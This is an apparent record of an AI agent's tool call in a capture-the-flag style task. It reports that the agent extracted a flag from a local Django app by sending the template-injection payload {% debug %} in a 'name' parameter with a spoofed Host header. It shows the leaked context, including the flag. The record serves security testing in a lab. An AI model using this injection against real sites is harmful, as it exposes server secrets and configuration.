# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## Flag 提取成功\n主体: http://127.0.0.1:32816/greet/?name={% debug %}\n动作: 发送 Django SSTI payload `{% debug %}` 并携带 Host: localhost:32816\n观测: 响应体返回 `Hello, {'FLAG': 'flag{fa1d018a-9a02-4ccb-a2d4-98ec79c62603}'}`，flag 以字典键值对形式直接暴露在模板上下文中\n控制含义: flag 已通过 Django debug 标签从模板上下文变量中提取，任务目标达成","identifier":"flag_extracted_via_ssti","next_movements":[{"id":"ssti_mro_exploit","op":"done"}]}
```

